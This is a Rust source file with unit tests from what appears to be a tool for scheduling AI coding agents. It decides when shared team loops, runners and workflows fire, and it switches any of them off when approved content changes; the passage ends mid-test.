//! Watched-field comparison, reconciliation and fire / launch / confirm
//! decisions for shared loops and runners, and the same comparison and the
//! runtime workflow for shared workflows.
//!
//! Watched content is compared with the derived `==`: the parser already
//! stores sanitized values with defaults applied and `preset` as literal text.
//! Every lookup is by identity (library, kind, `name`; a shared workflow's is
//! its team item id), never by position.

use uuid::Uuid;

use super::resolve::resolve_preset;
use super::{
    LibItemKey, LibLoop, LibRunner, LibWorkflow, LoopContent, LoopOffReason, ParsedLibrary,
    PresetResolution, RunnerContent, SharedLoopState, SharedRunnerConfirmation,
    SharedWorkflowState, SharedWorkflowStatus, WorkflowStepContent, WorkflowSwitchedOff,
    content_changes,
};
use crate::workflow::{Isolation, ReviewStep, StepAgent, StepRef, Workflow};
use crate::{AgentPreset, SavedAgent, saved_agent};

// --- Lookups by identity ---

pub fn find_loop<'a>(parsed: &'a ParsedLibrary, name: &str) -> Option<&'a LibLoop> {
    parsed.loops.iter().find(|l| l.name == name)
}

pub fn find_runner<'a>(parsed: &'a ParsedLibrary, name: &str) -> Option<&'a LibRunner> {
    parsed.runners.iter().find(|r| r.name == name)
}

pub fn find_shared_loop<'a>(
    states: &'a [SharedLoopState],
    library: Uuid,
    name: &str,
) -> Option<&'a SharedLoopState> {
    states
        .iter()
        .find(|s| s.library == library && s.name == name)
}

pub fn find_confirmation<'a>(
    confirmations: &'a [SharedRunnerConfirmation],
    library: Uuid,
    name: &str,
) -> Option<&'a SharedRunnerConfirmation> {
    confirmations
        .iter()
        .find(|c| c.library == library && c.name == name)
}

/// A runner's `preset` → the agent to launch: `Ok(None)` = the toolbar's
/// preset, `Err(literal)` = unresolved.
fn preset_id_of(preset: Option<&str>, presets: &[AgentPreset]) -> Result<Option<Uuid>, String> {
    match resolve_preset(preset, presets) {
        PresetResolution::Unnamed => Ok(None),
        PresetResolution::Preset(id) => Ok(Some(id)),
        PresetResolution::NotFound(p) => Err(p),
    }
}

/// The agent a shared loop runs with: the preset its `preset` names or,
/// without one, the preset pinned when it was switched on. Never the
/// toolbar's preset or any other stand-in: an unresolved agent switches the
/// loop off.
pub fn loop_agent(
    preset: Option<&str>,
    pinned: Option<Uuid>,
    presets: &[AgentPreset],
) -> Result<Uuid, LoopOffReason> {
    match resolve_preset(preset, presets) {
        PresetResolution::Preset(id) => Ok(id),
        PresetResolution::NotFound(p) => Err(LoopOffReason::PresetNotFound(p)),
        PresetResolution::Unnamed => match saved_agent(pinned, presets) {
            SavedAgent::Preset(p) => Ok(p.id),
            SavedAgent::Missing => Err(LoopOffReason::PinnedPresetDeleted),
            SavedAgent::Current => Err(LoopOffReason::NoAgentPinned),
        },
    }
}

// --- Reconciliation after a successful read ---

/// Reconcile the switched-on loops of `library` with a successful read of its
/// file (never after a `FileError`). A loop no longer loaded loses its state
/// silently; one whose content changed loses it and its name is returned.
pub fn reconcile_loops(
    library: Uuid,
    parsed: &ParsedLibrary,
    states: &mut Vec<SharedLoopState>,
) -> Vec<String> {
    let mut switched_off = Vec::new();
    states.retain(|s| {
        if s.library != library {
            return true;
        }
        match find_loop(parsed, &s.name) {
            None => false,
            Some(l) if l.content != s.approved => {
                switched_off.push(s.name.clone());
                false
            }
            Some(_) => true,
        }
    });
    switched_off
}

/// Reconcile the shared workflows of `library` with a successful read of its
/// items (never after a `FileError`). A state whose item is loaded takes the
/// item's current name (a rename is not a content change); one that is on and
/// whose content differs from what the member approved is switched off and
/// reported with what changed. A state is never deleted, and one whose item is
/// not loaded is left exactly as it is: it cannot run
/// ([`SharedWorkflowStatus::Gone`]), and the member may still want its history.
pub fn reconcile_workflows(
    library: Uuid,
    parsed: &ParsedLibrary,
    states: &mut [SharedWorkflowState],
) -> Vec<WorkflowSwitchedOff> {
    let mut switched_off = Vec::new();
    for state in states.iter_mut().filter(|s| s.library == library) {
        let Some(loaded) = parsed.workflows.iter().find(|w| w.id == state.item) else {
            continue;
        };
        if state.name != loaded.name {
            state.name = loaded.name.clone();
        }
        if state.enabled && loaded.content != state.approved {
            state.enabled = false;
            switched_off.push(WorkflowSwitchedOff {
                name: state.name.clone(),
                changes: content_changes(&state.approved, &loaded.content),
            });
        }
    }
    switched_off
}

/// The agent of one step: the preset whose name is exactly `step.preset`, else
/// the local preset `pin` names. `preset_id: None` (and the name kept in
/// `preset_name`, the form `Workflow` uses for a name it cannot resolve) when
/// neither is here. Never the toolbar's preset or any other stand-in.
fn step_agent(step: &WorkflowStepContent, pin: Option<Uuid>, presets: &[AgentPreset]) -> StepAgent {
    let preset_id = presets
        .iter()
        .find(|p| p.name == step.preset)
        .map(|p| p.id)
        .or_else(|| pin.filter(|id| presets.iter().any(|p| p.id == *id)));
    StepAgent {
        preset_id,
        preset_name: preset_id.is_none().then(|| step.preset.clone()),
        model: step.model.clone(),
        effort: step.effort.clone(),
        auto_mode_presses: step.auto_mode_presses,
    }
}

/// The workflow the run engine and the Workflows view use for a shared
/// workflow on this computer, and where it stands.
///
/// The workflow is always built, from the **approved** content and never from
/// `loaded` (which may have been changed by the team since): the id is
/// `state.run_id`, it always runs in a worktree, it never chains, and what
/// happens on a pass and whether a task is filed are the member's
/// (`state.on_pass`, `state.task_on_changes`). Each step's agent resolves by
/// exact preset name first and by `state.pins` second. `enabled` is true only
/// when the status is [`SharedWorkflowStatus::On`].
///
/// The status is decided in this order: `!available` (the library's items are
/// not loaded, or its file is in error) is `Unavailable`; no `loaded` item is
/// `Gone`; `loaded` content differing from the approved is `Changed`;
/// `!state.enabled` is `Off`; a step whose agent does not resolve is `NoAgent`;
/// a workflow that fails [`Workflow::validate`] is `Invalid`; else `On`.
/// Whatever `validate` requires of a personal workflow therefore holds for a
/// shared one.
///
/// `validate` only checks that `project_id` is not nil. Neither that the
/// project still exists here nor its name is known to this function: the
/// caller checks the first before it runs anything (as a shared loop's fire
/// does) and fills `project_name` for display. `project_key` stays `None`.
pub fn shared_workflow_runtime(
    state: &SharedWorkflowState,
    loaded: Option<&LibWorkflow>,
    available: bool,
    presets: &[AgentPreset],
) -> (Workflow, SharedWorkflowStatus) {
    let approved = &state.approved;
    let pin = |review: Option<Uuid>| {
        state
            .pins
            .iter()
            .find(|p| p.review == review)
            .map(|p| p.preset_id)
    };
    let mut workflow = Workflow {
        id: state.run_id,
        name: state.name.clone(),
        project_id: state.project_id,
        project_key: None,
        project_name: String::new(),
        prompt: approved.prompt.clone(),
        author: step_agent(&approved.author, pin(None), presets),
        reviews: approved
            .reviews
            .iter()
            .map(|review| ReviewStep {
                id: review.id,
                name: review.name.clone(),
                agent: step_agent(&review.agent, pin(Some(review.id)), presets),
                prompt: review.prompt.clone(),
            })
            .collect(),
        // What the member was shown and approved, and never what the team has
        // changed it to since: a change switches the workflow off first.
        commands: approved.commands.clone(),
        max_fix_rounds: approved.max_fix_rounds,
        isolation: Isolation::Worktree,
        schedule: approved.schedule.clone(),
        only_when_changed: approved.only_when_changed,
        max_runs_per_day: approved.max_runs_per_day,
        step_timeout_minutes: approved.step_timeout_minutes,
        on_pass: state.on_pass,
        task_on_changes: state.task_on_changes,
        after: None,
        keep_panes: approved.keep_panes,
        enabled: false,
    };
    let status = workflow_status(state, loaded, available, &workflow, presets);
    workflow.enabled = status == SharedWorkflowStatus::On;
    (workflow, status)
}

/// The status of [`shared_workflow_runtime`], given the workflow built from the
/// approved content.
fn workflow_status(
    state: &SharedWorkflowState,
    loaded: Option<&LibWorkflow>,
    available: bool,
    workflow: &Workflow,
    presets: &[AgentPreset],
) -> SharedWorkflowStatus {
    if !available {
        return SharedWorkflowStatus::Unavailable;
    }
    let Some(loaded) = loaded else {
        return SharedWorkflowStatus::Gone;
    };
    if loaded.content != state.approved {
        return SharedWorkflowStatus::Changed(content_changes(&state.approved, &loaded.content));
    }
    if !state.enabled {
        return SharedWorkflowStatus::Off;
    }
    if let Some((step, _)) = workflow
        .steps()
        .find(|(_, agent)| agent.preset_id.is_none())
    {
        let review = match step {
            StepRef::Author => None,
            StepRef::Review(index) => workflow.reviews.get(index).map(|r| r.id),
        };
        return SharedWorkflowStatus::NoAgent { review };
    }
    let problems = workflow.validate(presets, &[]);
    if problems.is_empty() {
        SharedWorkflowStatus::On
    } else {
        SharedWorkflowStatus::Invalid(problems)
    }
}

// --- Fire decision ---

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum FireMode {
    /// `now_tod` is seconds since local midnight.
    Scheduled { now: u64, now_tod: u32 },
    /// A click on the row: ignores the schedule.
    Manual,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum SkipReason {
    Off,
    FileError,
    Gone,
    /// The loaded content differs from the approved one.
    Changed,
    NotDue,
}

#[derive(Clone, Debug, PartialEq)]
pub enum FireCheck {
    /// Run it, building the agent from the compared `content`.
    Fire {
        content: LoopContent,
        preset_id: Uuid,
    },
    /// Due (or clicked) with the approved content, but its agent does not
    /// resolve: switch it off with this reason and run nothing.
    SwitchOff(LoopOffReason),
    Skip(SkipReason),
}

/// Decide, at fire time, whether a shared loop runs. The agent is checked
/// last, so a loop is switched off for it only when it would otherwise run;
/// the caller still checks a run in flight and the project.
pub fn loop_fire_check(
    state: Option<&SharedLoopState>,
    loaded: Option<&LibLoop>,
    file_ok: bool,
    presets: &[AgentPreset],
    mode: FireMode,
) -> FireCheck {
    let Some(state) = state else {
        return FireCheck::Skip(SkipReason::Off);
    };
    if !file_ok {
        return FireCheck::Skip(SkipReason::FileError);
    }
    let Some(loaded) = loaded else {
        return FireCheck::Skip(SkipReason::Gone);
    };
    if loaded.content != state.approved {
        return FireCheck::Skip(SkipReason::Changed);
    }
    if let FireMode::Scheduled { now, now_tod } = mode
        && !loaded.content.schedule.is_due(state.last_run, now, now_tod)
    {
        return FireCheck::Skip(SkipReason::NotDue);
    }
    match loop_agent(
        loaded.content.preset.as_deref(),
        state.pinned_preset_id,
        presets,
    ) {
        Ok(preset_id) => FireCheck::Fire {
            content: loaded.content.clone(),
            preset_id,
        },
        Err(reason) => FireCheck::SwitchOff(reason),
    }
}

// --- Runner launch decision ---

#[derive(Clone, Debug, PartialEq)]
pub enum RunnerLaunch {
    Gone,
    Unavailable(String),
    /// Show the confirmation dialog with this loaded content.
    NeedsConfirm(RunnerContent),
    /// Go ahead, building the prompt from the compared `content`.
    Proceed {
        content: RunnerContent,
        preset_id: Option<Uuid>,
    },
}

/// Decide, at launch time, how a shared runner runs.
pub fn runner_launch(
    confirm: Option<&SharedRunnerConfirmation>,
    loaded: Option<&LibRunner>,
    presets: &[AgentPreset],
) -> RunnerLaunch {
    let Some(loaded) = loaded else {
        return RunnerLaunch::Gone;
    };
    let preset_id = match preset_id_of(loaded.content.preset.as_deref(), presets) {
        Ok(id) => id,
        Err(p) => return RunnerLaunch::Unavailable(p),
    };
    match confirm {
        Some(c) if c.confirmed == loaded.content => RunnerLaunch::Proceed {
            content: loaded.content.clone(),
            preset_id,
        },
        _ => RunnerLaunch::NeedsConfirm(loaded.content.clone()),
    }
}

// --- Confirm dialogs ---

/// What confirming a dialog that shows `shown` does.
#[derive(Clone, Debug, PartialEq)]
pub enum ConfirmCheck<C> {
    Commit,
    /// The loaded content changed: show the dialog again with it.
    Reshow(C),
    Close,
}

pub fn confirm_check<C: PartialEq + Clone>(shown: &C, loaded: Option<&C>) -> ConfirmCheck<C> {
    match loaded {
        None => ConfirmCheck::Close,
        Some(l) if l != shown => ConfirmCheck::Reshow(l.clone()),
        Some(_) => ConfirmCheck::Commit,
    }
}

#[derive(Clone, Debug, PartialEq)]
pub enum TurnOnRequest {
    /// Open the turn-on dialog with this content and nothing picked.
    NeedsProjectAndConfirm(LoopContent),
    Gone,
    Unavailable(String),
}

/// Ask to switch a shared loop on: it always needs a project and a
/// confirmation of the loaded content, and an agent when it has no `preset`.
pub fn request_turn_on(loaded: Option<&LibLoop>, presets: &[AgentPreset]) -> TurnOnRequest {
    let Some(loaded) = loaded else {
        return TurnOnRequest::Gone;
    };
    match preset_id_of(loaded.content.preset.as_deref(), presets) {
        Err(p) => TurnOnRequest::Unavailable(p),
        Ok(_) => TurnOnRequest::NeedsProjectAndConfirm(loaded.content.clone()),
    }
}

#[derive(Clone, Debug, PartialEq)]
pub enum TurnOn {
    On,
    /// No `preset` and no agent picked.
    NeedsAgent,
    /// The content changed, or the picked agent was deleted: show the dialog
    /// again with this content and nothing picked.
    Reshow(LoopContent),
    Close,
    Unavailable(String),
}

/// Confirm the turn-on dialog of `key`, which showed `shown`. On success the
/// dialog's snapshot is approved and the loop is armed at `now`, like a new
/// local loop. Without `preset` the `agent` pick is required and pinned; with
/// one it is ignored (the name is resolved at fire time).
#[allow(clippy::too_many_arguments)]
pub fn turn_on(
    states: &mut Vec<SharedLoopState>,
    key: &LibItemKey,
    shown: &LoopContent,
    loaded: Option<&LibLoop>,
    project_id: Uuid,
    agent: Option<Uuid>,
    presets: &[AgentPreset],
    now: u64,
) -> TurnOn {
    match confirm_check(shown, loaded.map(|l| &l.content)) {
        ConfirmCheck::Close => return TurnOn::Close,
        ConfirmCheck::Reshow(c) => return TurnOn::Reshow(c),
        ConfirmCheck::Commit => {}
    }
    if let Err(p) = preset_id_of(shown.preset.as_deref(), presets) {
        return TurnOn::Unavailable(p);
    }
    let pinned_preset_id = if shown.preset.is_some() {
        None
    } else {
        let Some(id) = agent else {
            return TurnOn::NeedsAgent;
        };
        if !presets.iter().any(|p| p.id == id) {
            return TurnOn::Reshow(shown.clone());
        }
        Some(id)
    };
    turn_off(states, key.library, &key.name);
    states.push(SharedLoopState {
        library: key.library,
        name: key.name.clone(),
        run_id: Uuid::new_v4(),
        project_id,
        last_run: Some(now),
        approved: shown.clone(),
        pinned_preset_id,
    });
    TurnOn::On
}

/// Switch a shared loop off, forgetting its approved content and pin. Always
/// allowed. Returns whether it was on.
pub fn turn_off(states: &mut Vec<SharedLoopState>, library: Uuid, name: &str) -> bool {
    let before = states.len();
    states.retain(|s| !(s.library == library && s.name == name));
    states.len() != before
}

#[derive(Clone, Debug, PartialEq)]
pub enum RunnerConfirm {
    /// Confirmation recorded: open the normal "Run task" details dialog.
    OpenDetails,
    Reshow(RunnerContent),
    Close,
    Unavailable(String),
}

/// Confirm the confirmation dialog of runner `key`, which showed `shown`; the
/// snapshot replaces any earlier confirmation of that runner.
pub fn confirm_runner(
    confirmations: &mut Vec<SharedRunnerConfirmation>,
    key: &LibItemKey,
    shown: &RunnerContent,
    loaded: Option<&LibRunner>,
    presets: &[AgentPreset],
) -> RunnerConfirm {
    match confirm_check(shown, loaded.map(|r| &r.content)) {
        ConfirmCheck::Close => return RunnerConfirm::Close,
        ConfirmCheck::Reshow(c) => return RunnerConfirm::Reshow(c),
        ConfirmCheck::Commit => {}
    }
    if let Err(p) = preset_id_of(shown.preset.as_deref(), presets) {
        return RunnerConfirm::Unavailable(p);
    }
    confirmations.retain(|c| !(c.library == key.library && c.name == key.name));
    confirmations.push(SharedRunnerConfirmation {
        library: key.library,
        name: key.name.clone(),
        confirmed: shown.clone(),
    });
    RunnerConfirm::OpenDetails
}

// --- Loop row ---

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LoopToggle {
    TurnOn,
    TurnOff,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LoopRow {
    pub on: bool,
    pub toggle: LoopToggle,
    /// "Turn off" is always enabled; "Turn on…" only with a resolvable preset.
    pub toggle_enabled: bool,
    /// An on row is always clickable: the click is a run, which switches an
    /// unresolved loop off.
    pub clickable: bool,
    pub agent: Option<Uuid>,
    pub unavailable: Option<LoopOffReason>,
}

pub fn loop_row(
    state: Option<&SharedLoopState>,
    loaded: &LibLoop,
    presets: &[AgentPreset],
) -> LoopRow {
    let preset = loaded.content.preset.as_deref();
    let agent = match state {
        Some(s) => loop_agent(preset, s.pinned_preset_id, presets).map(Some),
        None => match resolve_preset(preset, presets) {
            PresetResolution::Preset(id) => Ok(Some(id)),
            PresetResolution::Unnamed => Ok(None),
            PresetResolution::NotFound(p) => Err(LoopOffReason::PresetNotFound(p)),
        },
    };
    let on = state.is_some();
    let unavailable = agent.as_ref().err().cloned();
    LoopRow {
        on,
        toggle: if on {
            LoopToggle::TurnOff
        } else {
            LoopToggle::TurnOn
        },
        toggle_enabled: on || unavailable.is_none(),
        clickable: on || unavailable.is_none(),
        agent: agent.ok().flatten(),
        unavailable,
    }
}

#[cfg(test)]
mod tests {
    use super::{
        ConfirmCheck, FireCheck, FireMode, LoopToggle, RunnerConfirm, RunnerLaunch, SkipReason,
        TurnOn, TurnOnRequest, confirm_check, confirm_runner, find_confirmation, find_loop,
        find_runner, find_shared_loop, loop_fire_check, loop_row, reconcile_loops, request_turn_on,
        runner_launch, turn_off, turn_on,
    };
    use crate::library::parse::parse_library;
    use crate::library::{
        LibItemKey, LibKind, LibLoop, LibRunner, LoopContent, LoopOffReason, ParsedLibrary,
        RunnerContent, SharedLoopState, SharedRunnerConfirmation,
    };
    use crate::{AgentPreset, LoopSchedule, PostRunAction, Runner, Settings};
    use uuid::Uuid;

    const LIB: Uuid = Uuid::from_u128(0xA1);
    const OTHER_LIB: Uuid = Uuid::from_u128(0xA2);
    const CLAUDE_ID: Uuid = Uuid::from_u128(0xC1);
    const CODEX_ID: Uuid = Uuid::from_u128(0xC2);
    const PROJECT: Uuid = Uuid::from_u128(0x50);
    const T0: u64 = 1_700_000_000;

    fn preset(name: &str, id: Uuid) -> AgentPreset {
        let mut p = AgentPreset::shell();
        p.name = name.to_string();
        p.id = id;
        p
    }

    fn claude() -> Vec<AgentPreset> {
        vec![preset("Claude", CLAUDE_ID)]
    }

    fn parse(text: &str) -> ParsedLibrary {
        parse_library(text).expect("library file parses")
    }

    fn loop_key(name: &str) -> LibItemKey {
        LibItemKey {
            library: LIB,
            kind: LibKind::Loop,
            name: name.to_string(),
        }
    }

    fn runner_key(name: &str) -> LibItemKey {
        LibItemKey {
            library: LIB,
            kind: LibKind::Runner,
            name: name.to_string(),
        }
    }

    fn loop_content(prompt: &str) -> LoopContent {
        LoopContent {
            prompt: prompt.to_string(),
            preset: Some("Claude".to_string()),
            auto_mode_presses: 0,
            schedule: LoopSchedule::EveryHours { hours: 1 },
            post_run: PostRunAction::Leave,
        }
    }

    fn lib_loop(name: &str, content: LoopContent) -> LibLoop {
        LibLoop {
            name: name.to_string(),
            content,
        }
    }

    fn runner_content(prompt: &str) -> RunnerContent {
        RunnerContent {
            prompt: prompt.to_string(),
            preset: Some("Claude".to_string()),
            auto_mode_presses: 3,
            placement: crate::RunnerPlacement::default(),
            require_input: false,
        }
    }

    fn lib_runner(name: &str, content: RunnerContent) -> LibRunner {
        LibRunner {
            name: name.to_string(),
            content,
        }
    }

    fn on_state(name: &str, approved: LoopContent, last_run: u64) -> SharedLoopState {
        SharedLoopState {
            library: LIB,
            name: name.to_string(),
            run_id: Uuid::from_u128(0x77),
            project_id: PROJECT,
            last_run: Some(last_run),
            approved,
            pinned_preset_id: None,
        }
    }

    fn confirmation(name: &str, confirmed: RunnerContent) -> SharedRunnerConfirmation {
        SharedRunnerConfirmation {
            library: LIB,
            name: name.to_string(),
            confirmed,
        }
    }

    fn scheduled(now: u64) -> FireMode {
        FireMode::Scheduled { now, now_tod: 0 }
    }

    const WATCHED_BASE: &str = r#"
[[loops]]
name = "L"
prompt = "go"
preset = "Claude"
auto_mode_presses = 1
schedule = { kind = "every_minutes", minutes = 5 }
post_run = "leave"
"#;

    /// Switch `L` on from `approved_file`, then reconcile with `new_file`.
    fn reload(approved_file: &str, new_file: &str) -> (Vec<String>, Vec<SharedLoopState>) {
        let approved = find_loop(&parse(approved_file), "L")
            .expect("L is loaded")
            .content
            .clone();
        let mut states = vec![on_state("L", approved, T0)];
        let new = parse(new_file);
        let off = reconcile_loops(LIB, &new, &mut states);
        (off, states)
    }

    fn assert_switched_off(new_file: &str) {
        assert_switched_off_from(WATCHED_BASE, new_file);
    }

    fn assert_switched_off_from(approved_file: &str, new_file: &str) {
        let (off, states) = reload(approved_file, new_file);
        assert_eq!(off, vec!["L".to_string()], "{new_file}");
        assert!(states.is_empty(), "{new_file}");
        let new = parse(new_file);
        assert_eq!(
            loop_fire_check(
                find_shared_loop(&states, LIB, "L"),
                find_loop(&new, "L"),
                true,
                &claude(),
                scheduled(T0 + 10_000_000),
            ),
            FireCheck::Skip(SkipReason::Off)
        );
    }

    fn assert_still_on(new_file: &str) {
        let (off, states) = reload(WATCHED_BASE, new_file);
        assert!(off.is_empty(), "{new_file}");
        assert_eq!(states.len(), 1, "{new_file}");
        assert_eq!(states[0].last_run, Some(T0), "{new_file}");
    }

    // --- Every watched loop field switches the loop off ---

    #[test]
    fn prompt_change_switches_off() {
        assert_switched_off(&WATCHED_BASE.replace("prompt = \"go\"", "prompt = \"stop\""));
    }

    #[test]
    fn preset_case_change_switches_off() {
        assert_switched_off(&WATCHED_BASE.replace("\"Claude\"", "\"claude\""));
    }

    #[test]
    fn preset_removed_switches_off() {
        assert_switched_off(&WATCHED_BASE.replace("preset = \"Claude\"\n", ""));
    }

    #[test]
    fn preset_added_switches_off() {
        let without = WATCHED_BASE.replace("preset = \"Claude\"\n", "");
        assert_switched_off_from(&without, WATCHED_BASE);
    }

    /// The added `preset` resolves to the same `C` as the pin; still off.
    #[test]
    fn preset_added_to_a_pinned_loop_switches_off_and_drops_the_pin() {
        let without = WATCHED_BASE.replace("preset = \"Claude\"\n", "");
        let approved = find_loop(&parse(&without), "L").unwrap().content.clone();
        let mut state = on_state("L", approved, T0);
        state.pinned_preset_id = Some(CLAUDE_ID);
        let mut states = vec![state];
        let new = parse(WATCHED_BASE);
        assert_eq!(
            reconcile_loops(LIB, &new, &mut states),
            vec!["L".to_string()]
        );
        assert!(states.is_empty());
        assert_eq!(
            loop_fire_check(
                find_shared_loop(&states, LIB, "L"),
                find_loop(&new, "L"),
                true,
                &claude(),
                scheduled(T0 + 10_000_000),
            ),
            FireCheck::Skip(SkipReason::Off)
        );
        let loaded = find_loop(&new, "L").unwrap();
        assert_eq!(
            request_turn_on(Some(loaded), &claude()),
            TurnOnRequest::NeedsProjectAndConfirm(loaded.content.clone())
        );
        assert_eq!(loaded.content.preset.as_deref(), Some("Claude"));
    }

    #[test]
    fn auto_mode_presses_change_switches_off() {
        assert_switched_off(
            &WATCHED_BASE.replace("auto_mode_presses = 1", "auto_mode_presses = 2"),
        );
    }

    #[test]
    fn schedule_change_switches_off() {
        assert_switched_off(&WATCHED_BASE.replace("minutes = 5", "minutes = 6"));
        assert_switched_off(&WATCHED_BASE.replace(
            "{ kind = \"every_minutes\", minutes = 5 }",
            "{ kind = \"every_hours\", hours = 5 }",
        ));
    }

    #[test]
    fn post_run_change_switches_off() {
        assert_switched_off(&WATCHED_BASE.replace("post_run = \"leave\"", "post_run = \"exit\""));
    }

    #[test]
    fn watched_compare_missing_post_run_equals_leave() {
        assert_still_on(&WATCHED_BASE.replace("post_run = \"leave\"\n", ""));
    }

    #[test]
    fn watched_compare_empty_preset_differs_from_absent() {
        let without = WATCHED_BASE.replace("preset = \"Claude\"\n", "");
        let empty = WATCHED_BASE.replace("preset = \"Claude\"", "preset = \"\"");
        assert_switched_off_from(&without, &empty);
    }

    #[test]
    fn switch_off_reports_the_loop_name_only_once() {
        let file = format!("{WATCHED_BASE}\n[[loops]]\nname = \"M\"\nprompt = \"m\"\n");
        let new = file.replace("prompt = \"go\"", "prompt = \"stop\"");
        let parsed_old = parse(&file);
        let mut states = vec![
            on_state(
                "L",
                find_loop(&parsed_old, "L").unwrap().content.clone(),
                T0,
            ),
            on_state(
                "M",
                find_loop(&parsed_old, "M").unwrap().content.clone(),
                T0,
            ),
        ];
        let off = reconcile_loops(LIB, &parse(&new), &mut states);
        assert_eq!(off, vec!["L".to_string()]);
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].name, "M");
    }

    // --- Unrelated changes and ignored fields keep the loop on ---

    #[test]
    fn change_to_another_item_keeps_loop_on() {
        let file = format!(
            "{WATCHED_BASE}\n[[loops]]\nname = \"M\"\nprompt = \"m\"\n[[runners]]\nname = \"R\"\nprompt = \"r\"\n"
        );
        let (off, states) = reload(
            &file,
            &file
                .replace("prompt = \"m\"", "prompt = \"m2\"")
                .replace("prompt = \"r\"", "prompt = \"r2\""),
        );
        assert!(off.is_empty());
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].last_run, Some(T0));
    }

    #[test]
    fn ignored_fields_never_switch_off() {
        assert_still_on(&format!("{WATCHED_BASE}enabled = false\n"));
        assert_still_on(&format!(
            "{WATCHED_BASE}project_id = \"00000000-0000-0000-0000-000000000009\"\nlast_run = 5\nid = 3\npreset_id = [1]\n"
        ));
    }

    #[test]
    fn reconcile_leaves_other_libraries_alone() {
        let approved = loop_content("go");
        let mut other = on_state("L", approved.clone(), T0);
        other.library = OTHER_LIB;
        let mut states = vec![on_state("L", approved, T0), other.clone()];
        let off = reconcile_loops(LIB, &ParsedLibrary::default(), &mut states);
        assert!(off.is_empty());
        assert_eq!(states, vec![other]);
    }

    // --- A loaded loop is off whatever the file says ---

    #[test]
    fn enabled_in_file_is_still_off_and_never_fires() {
        let parsed = parse(
            r#"
[[loops]]
name = "L"
enabled = true
project_id = "00000000-0000-0000-0000-000000000050"
last_run = 0
schedule = { kind = "every_minutes", minutes = 1 }
"#,
        );
        let mut states: Vec<SharedLoopState> = Vec::new();
        assert!(reconcile_loops(LIB, &parsed, &mut states).is_empty());
        assert!(states.is_empty());
        let loaded = find_loop(&parsed, "L");
        assert!(loaded.is_some());
        assert_eq!(
            loop_fire_check(None, loaded, true, &claude(), scheduled(10_000_000)),
            FireCheck::Skip(SkipReason::Off)
        );
        assert!(!loop_row(None, loaded.unwrap(), &claude()).on);
    }

    #[test]
    fn freshly_loaded_loop_never_fires_over_ten_hourly_ticks() {
        let parsed = parse(
            "[[loops]]\nname = \"L\"\nschedule = { kind = \"every_minutes\", minutes = 1 }\n",
        );
        let loaded = find_loop(&parsed, "L");
        let fires = (1..=10)
            .filter(|i| {
                matches!(
                    loop_fire_check(None, loaded, true, &claude(), scheduled(T0 + i * 3600)),
                    FireCheck::Fire { .. }
                )
            })
            .count();
        assert_eq!(fires, 0);
    }

    // --- Switching on arms the loop like a new local one ---

    #[test]
    fn switched_on_at_t0_fires_after_one_full_interval_in_p() {
        let loaded = lib_loop("L", loop_content("go"));
        let mut states = Vec::new();
        let shown = loaded.content.clone();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &shown,
                Some(&loaded),
                PROJECT,
                None,
                &claude(),
                T0
            ),
            TurnOn::On
        );
        let state = find_shared_loop(&states, LIB, "L").expect("switched on");
        assert_eq!(state.project_id, PROJECT);
        assert_eq!(state.last_run, Some(T0));
        assert_eq!(state.approved, shown);

        assert_eq!(
            loop_fire_check(
                Some(state),
                Some(&loaded),
                true,
                &claude(),
                scheduled(T0 + 3599)
            ),
            FireCheck::Skip(SkipReason::NotDue)
        );
        assert_eq!(
            loop_fire_check(
                Some(state),
                Some(&loaded),
                true,
                &claude(),
                scheduled(T0 + 3600)
            ),
            FireCheck::Fire {
                content: loop_content("go"),
                preset_id: CLAUDE_ID,
            }
        );
    }

    #[test]
    fn daily_at_already_passed_waits_for_next_day() {
        let mut content = loop_content("go");
        content.schedule = LoopSchedule::DailyAt { hour: 9, minute: 0 };
        let loaded = lib_loop("L", content.clone());
        let tod = 10 * 3600;
        let mut states = Vec::new();
        turn_on(
            &mut states,
            &loop_key("L"),
            &content,
            Some(&loaded),
            PROJECT,
            None,
            &claude(),
            T0,
        );
        let state = find_shared_loop(&states, LIB, "L");
        let at = |now: u64, now_tod: u32| {
            loop_fire_check(
                state,
                Some(&loaded),
                true,
                &claude(),
                FireMode::Scheduled { now, now_tod },
            )
        };
        assert_eq!(at(T0 + 60, tod + 60), FireCheck::Skip(SkipReason::NotDue));
        assert!(matches!(
            at(T0 + 23 * 3600, 9 * 3600),
            FireCheck::Fire { .. }
        ));
    }

    // --- Turning off ---

    #[test]
    fn turned_off_never_fires_and_turning_on_needs_project_and_confirm() {
        let loaded = lib_loop("L", loop_content("go"));
        let l = T0;
        let mut states = vec![on_state("L", loaded.content.clone(), l)];
        assert!(matches!(
            loop_fire_check(
                states.first(),
                Some(&loaded),
                true,
                &claude(),
                scheduled(l + 3600)
            ),
            FireCheck::Fire { .. }
        ));

        assert!(turn_off(&mut states, LIB, "L"));
        assert!(states.is_empty());
        for now in [l + 3600, l + 36_000] {
            assert_eq!(
                loop_fire_check(
                    find_shared_loop(&states, LIB, "L"),
                    Some(&loaded),
                    true,
                    &claude(),
                    scheduled(now)
                ),
                FireCheck::Skip(SkipReason::Off)
            );
        }
        assert_eq!(
            request_turn_on(Some(&loaded), &claude()),
            TurnOnRequest::NeedsProjectAndConfirm(loop_content("go"))
        );
        let row = loop_row(None, &loaded, &claude());
        assert_eq!(row.toggle, LoopToggle::TurnOn);
        assert!(row.toggle_enabled);
        assert!(!turn_off(&mut states, LIB, "L"));
    }

    #[test]
    fn renamed_local_preset_keeps_it_on_until_due_and_turn_off_works() {
        let loaded = lib_loop("L", every_minute(loop_content("go")));
        let mut states = vec![on_state("L", loaded.content.clone(), T0)];
        let renamed = vec![preset("Claude2", CLAUDE_ID)];

        assert_eq!(
            loop_fire_check(
                states.first(),
                Some(&loaded),
                true,
                &renamed,
                scheduled(T0 + 30)
            ),
            FireCheck::Skip(SkipReason::NotDue)
        );
        let row = loop_row(states.first(), &loaded, &renamed);
        assert!(row.on);
        assert_eq!(row.toggle, LoopToggle::TurnOff);
        assert!(row.toggle_enabled);
        assert!(row.clickable);
        assert_eq!(
            row.unavailable,
            Some(LoopOffReason::PresetNotFound("Claude".to_string()))
        );
        assert_eq!(
            loop_row(states.first(), &loaded, &claude()).unavailable,
            None
        );

